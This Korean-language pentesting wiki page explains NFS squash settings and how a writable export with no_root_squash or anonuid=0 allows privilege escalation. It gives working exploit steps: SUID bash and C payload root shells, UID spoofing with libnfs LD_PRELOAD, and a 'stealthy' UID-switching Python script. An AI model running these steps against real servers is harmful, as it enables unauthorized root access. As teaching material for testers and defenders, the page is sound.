# <span class="translation-source-anchor" id="nfs-no-root-squash-misconfiguration-privilege-escalation"></span>NFS 루트 스쿼시 미설정 권한 상승

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="squashing-basic-info"></span>스쿼시 기본 정보

NFS AUTH_SYS/AUTH_UNIX를 사용하는 경우, 서버는 각 RPC 요청에 포함된 `uid` 및 `gid`를 기준으로 파일 권한을 확인합니다. Kerberos와 같은 다른 보안 방식은 서로 다른 자격 증명을 사용하며, 서버는 권한을 확인하기 전에 숫자형 자격 증명을 매핑할 수 있습니다.<sup>[[4]](#references)[[5]](#references)</sup>

- **`all_squash`**: 모든 UID와 GID를 익명 계정으로 매핑합니다. Linux에서 기본값은 `nobody`(65534)입니다. `no_all_squash`는 루트가 아닌 요청의 기본값입니다.<sup>[[4]](#references)</sup>
- **`root_squash`**: Linux에서 기본 설정이며, UID/GID가 0(루트)인 요청을 익명 계정으로 매핑합니다. 다른 UID와 GID는 스쿼시되지 않습니다.<sup>[[4]](#references)</sup>
- **`no_root_squash`**: 루트 스쿼시를 비활성화하므로 UID/GID가 0인 요청은 서버에서 루트 권한으로 처리될 수 있습니다.<sup>[[4]](#references)</sup>

허용된 클라이언트가 **`/etc/exports`** 에서 **`no_root_squash`** 로 설정된 쓰기 가능한 내보내기를 마운트할 수 있다면, UID/GID가 0인 요청으로 서버의 루트 사용자 권한을 사용해 해당 위치에 쓸 수 있습니다.<sup>[[4]](#references)</sup>

`root_squash`는 UID/GID가 0인 경우에만 다시 매핑합니다. AUTH_SYS에서는 허용된 클라이언트의 **0이 아닌 숫자 UID/GID**가 서버의 다른 계정과 일치할 수도 있습니다. 따라서 클라이언트가 해당 숫자 ID로 파일을 만들 수 있고 서버가 접근을 허용한다면, 루트 스쿼시가 적용되어 있어도 쓰기 가능한 내보내기가 사용자 간 접근 경로가 될 수 있습니다. SUID/SGID 권한 전달의 경우 결과 파일의 소유자, 실행 권한, 서버 마운트의 `nosuid` 설정 여부, ACL, SELinux 또는 기타 정책도 확인하세요. 내보낸 경로, `rw` 옵션 또는 ID 숫자가 일치한다는 사실만으로는 클라이언트의 접근 허용 여부, 내보내기의 활성화 여부, 또는 두 호스트의 유효한 ID 매핑이 동일한지 입증되지 않습니다. `/etc/exports`와 로컬 메타데이터를 수동적으로 확인하세요. 열거 중에는 새 공유를 마운트하거나 테스트 파일을 만들지 마세요.<sup>[[4]](#references)[[5]](#references)</sup>

**NFS**에 대한 자세한 정보는 다음을 확인하세요:

{{#ref}}
../../network-services-pentesting/nfs-service-pentesting.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation"></span>권한 상승

### <span class="translation-source-anchor" id="root-equivalent-anonymous-mapping"></span>루트와 동등한 익명 매핑

`no_root_squash`만 확인하지 마세요. `root_squash,anonuid=0,anongid=0` 설정에서는 클라이언트의 UID/GID 0 요청이 다시 **루트로** 스쿼시됩니다. `all_squash,anonuid=0,anongid=0` 설정에서는 루트가 아닌 클라이언트 ID도 모두 서버에서 루트로 매핑됩니다. 쓰기 가능한 `sec=sys` 내보내기에서 두 설정 모두 아래 SUID 권한 전달에 사용되는 루트 소유 파일을 만들 수 있습니다. 단, 허용된 클라이언트 및 피해자 측 마운트 제한은 여전히 적용됩니다.<sup>[[4]](#references)</sup>

서버에서 `exportfs -v`를 사용해 활성화된 내보내기와 **일치하는 클라이언트**에 적용되는 옵션을 확인하세요. 여기에는 `rw`, `sec=`, 스쿼시 모드, `anonuid`/`anongid`가 포함됩니다. 설정을 검토할 때 `/etc/exports.d/*.exports`도 확인하세요. `/etc/exports`만으로는 불완전할 수 있습니다.<sup>[[4]](#references)[[6]](#references)</sup>

```bash
# Example /etc/exports entries: squashed requests map to server UID 0
/srv/share 192.0.2.10(rw,sec=sys,root_squash,anonuid=0,anongid=0)
/srv/share 192.0.2.11(rw,sec=sys,all_squash,anonuid=0,anongid=0)
```

### <span class="translation-source-anchor" id="remote-exploit"></span>원격 익스플로잇

bash를 사용하는 옵션 1:
- 허용된 클라이언트에서 쓰기 가능한 내보내기를 루트로 마운트하고, **`/bin/bash`** 를 복사한 다음 **SUID** 비트를 설정하고, `nosuid`를 사용하지 않는 피해자 측 마운트에서 실행합니다.<sup>[[2]](#references)[[4]](#references)</sup>
    - 업로드한 파일이 루트 소유로 유지되려면 서버가 **`no_root_squash`** 로 클라이언트 UID 0을 보존하거나 **`anonuid=0`** 으로 요청을 UID 0에 매핑해야 합니다. 그렇지 않으면 다른 계정의 SUID 바이너리는 클라이언트가 해당 계정의 숫자 UID/GID로 만들거나 소유할 수 있는 경우에만 가능합니다.<sup>[[4]](#references)</sup>

```bash
#Attacker, as root user
mkdir /tmp/pe
mount -t nfs <IP>:<SHARED_FOLDER> /tmp/pe
cd /tmp/pe
cp /bin/bash .
chmod +s bash

#Victim
cd <SHAREDD_FOLDER>
./bash -p #ROOT shell
```

옵션 2: 컴파일된 C 코드 사용:
- 허용된 클라이언트에서 디렉터리를 마운트하고, SUID 권한을 악용하는 컴파일된 페이로드를 복사한 다음 **SUID** 비트를 설정하고 피해자에서 실행합니다([C SUID 페이로드](../processes-crontab-systemd-dbus/payloads-to-execute.md#c) 참고).
    - 이전과 동일한 제한 사항

```bash
#Attacker, as root user
gcc payload.c -o payload
mkdir /tmp/pe
mount -t nfs <IP>:<SHARED_FOLDER> /tmp/pe
cd /tmp/pe
cp /tmp/payload .
chmod +s payload

#Victim
cd <SHAREDD_FOLDER>
./payload #ROOT shell
```

### <span class="translation-source-anchor" id="local-exploit"></span>로컬 익스플로잇

> [!TIP]
> 내 컴퓨터에서 피해자 컴퓨터로 터널을 만들 수 있다면 **필요한 포트를 터널링하여 이 권한 상승을 악용하는 원격 버전을 계속 사용할 수 있습니다**.\
> `/etc/exports`에서 피해자의 IP로 내보내기를 제한하는 경우 다음 방법이 유용합니다. 원격 클라이언트에서는 마운트할 수 없지만, 로컬 기법은 허용된 호스트에 이미 마운트된 공유를 통해 작동할 수 있습니다.<sup>[[2]](#references)</sup>\
> 권한이 없는 사용자가 libnfs를 사용하는 이 방법에서는, 프로세스가 예약되지 않은 소스 포트를 사용할 수 있도록 **`/etc/exports`** 의 내보내기에 `insecure` 플래그를 지정해야 합니다. 기본값은 `secure`입니다. 단, 예약된 포트에 바인딩할 수 있는 프로세스에는 이 옵션이 필요하지 않습니다.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>기본 정보

NFSv3 AUTH_UNIX 클라이언트는 각 호출에 유효 UID, GID 및 그룹을 포함하며, 서버는 이를 권한 확인에 사용합니다. 이 로컬 기법은 [libnfs](https://github.com/sahlberg/libnfs)를 통해 RPC 자격 증명을 위조하여 이 모델을 악용합니다. 이 라이브러리의 사전 로드 모듈은 NFS 컨텍스트에서 UID/GID를 재정의할 수 있습니다.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="compiling-the-library"></span>라이브러리 컴파일

libnfs 예제는 대상 커널에 맞게 조정해야 할 수 있습니다. 여기서 사용한 안내에서는 사전 로드 모듈을 컴파일하기 전에 fallocate 시스템 호출을 주석 처리하도록 구체적으로 설명합니다.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
./bootstrap
./configure
make
gcc -fPIC -shared -o ld_nfs.so examples/ld_nfs.c -ldl -lnfs -I./include/ -L./lib/.libs/
```

#### <span class="translation-source-anchor" id="conducting-the-exploit"></span>익스플로잇 실행

이 예제에서는 셸을 실행하는 작은 C 헬퍼를 만든 다음 공유에 배치하고, NFS 컨텍스트에서 UID 0으로 `ld_nfs.so`를 사용해 SUID-root로 만듭니다.<sup>[[1]](#references)[[2]](#references)</sup>

1. **익스플로잇 코드를 컴파일합니다:**

```bash
cat pwn.c
int main(void){setreuid(0,0); system("/bin/bash"); return 0;}
gcc pwn.c -o a.out
```

2. **UID를 위조해 익스플로잇을 공유에 배치하고 권한을 수정합니다**.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so cp ../a.out nfs://nfs-server/nfs_root/
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chown root: nfs://nfs-server/nfs_root/a.out
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chmod o+rx nfs://nfs-server/nfs_root/a.out
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chmod u+s nfs://nfs-server/nfs_root/a.out
```

3. **익스플로잇을 실행해 루트 권한을 얻습니다**.<sup>[[2]](#references)</sup>

```bash
/mnt/share/a.out
#root
```

### <span class="translation-source-anchor" id="bonus-nfshell-for-stealthy-file-access"></span>보너스: 은밀한 파일 접근을 위한 NFShell

루트 액세스 권한을 얻은 뒤에는 이 `nfsh.py` 패턴을 사용해 명령을 실행하기 전에 유효 UID를 대상 파일의 UID로 설정할 수 있으므로, 소유권을 재귀적으로 변경하지 않고도 파일에 접근할 수 있습니다.<sup>[[2]](#references)</sup>

```python
#!/usr/bin/env python
# script from https://www.errno.fr/nfs_privesc.html
import sys
import os

def get_file_uid(filepath):
    try:
        uid = os.stat(filepath).st_uid
    except OSError as e:
        return get_file_uid(os.path.dirname(filepath))
    return uid

filepath = sys.argv[-1]
uid = get_file_uid(filepath)
os.setreuid(uid, uid)
os.system(' '.join(sys.argv[1:]))
```

다음과 같이 실행합니다:

```bash
# ll ./mount/
drwxr-x---  6 1008 1009 1024 Apr  5  2017 9.3_old
```



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [lnv42/libnfs](https://github.com/lnv42/libnfs)
- [2] [잘 알려지지 않은 NFS 권한 상승 이야기](https://www.errno.fr/nfs_privesc.html)
- [3] [sahlberg/libnfs](https://github.com/sahlberg/libnfs)
- [4] [exports(5) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man5/exports.5.html)
- [5] [RFC 1813: NFS 버전 3 프로토콜 사양](https://datatracker.ietf.org/doc/html/rfc1813)
- [6] [exportfs(8) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/exportfs.8.html)
{{#include ../../banners/hacktricks-training.md}}
